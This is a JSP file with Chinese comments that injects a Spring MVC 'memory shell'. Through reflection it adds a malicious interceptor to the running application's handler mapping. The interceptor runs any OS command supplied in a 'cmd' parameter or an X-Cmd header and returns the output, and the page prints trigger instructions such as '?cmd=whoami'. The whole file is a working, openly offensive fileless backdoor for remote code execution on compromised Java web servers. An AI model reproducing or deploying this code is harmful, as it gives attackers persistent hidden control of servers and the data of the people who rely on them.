<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="java.lang.reflect.*" %>
<%@ page import="java.io.*" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="javax.servlet.http.*" %>
<%@ page import="java.util.*" %>
<%!
    // ============ 恶意拦截器（SpringMVC Interceptor 内存马） ============
    public class MemInterceptor implements org.springframework.web.servlet.HandlerInterceptor {
        public boolean preHandle(HttpServletRequest req, HttpServletResponse resp, Object handler) throws Exception {
            String cmd = req.getParameter("cmd");
            if (cmd == null) cmd = req.getHeader("X-Cmd");
            if (cmd != null) {
                Process p = Runtime.getRuntime().exec(cmd);
                BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                StringBuffer sb = new StringBuffer();
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append("\n");
                resp.getWriter().write("<pre>" + sb.toString() + "</pre>");
                return false; // 拦截，不走原 handler
            }
            return true;
        }
    }
%>
<%
    // ============ SpringMVC Interceptor 内存马注入 ============
    // 思路：拿 RequestMappingHandlerMapping → 反射获取 adaptedInterceptors → add 恶意拦截器
    try {
        org.springframework.web.context.WebApplicationContext ctx =
            org.springframework.web.context.support.WebApplicationContextUtils
                .getRequiredWebApplicationContext(request.getServletContext());

        org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping mapping =
            ctx.getBean(org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping.class);

        // 反射拿 adaptedInterceptors 列表
        Field field = org.springframework.web.servlet.handler.AbstractHandlerMapping.class
            .getDeclaredField("adaptedInterceptors");
        field.setAccessible(true);
        List<Object> interceptors = (List<Object>) field.get(mapping);
        interceptors.add(new MemInterceptor());

        out.print("✅ SpringMVC Interceptor 内存马注入成功！<br>");
        out.print("触发方式：任意路径 + <b>?cmd=whoami</b> 或 X-Cmd 头<br>");
        out.print("当前拦截器数量: " + interceptors.size());
    } catch (Throwable t) {
        out.print("❌ 注入失败（当前可能不是 Spring 项目）: " + t.getMessage());
        t.printStackTrace(new PrintWriter(out));
    }
%>
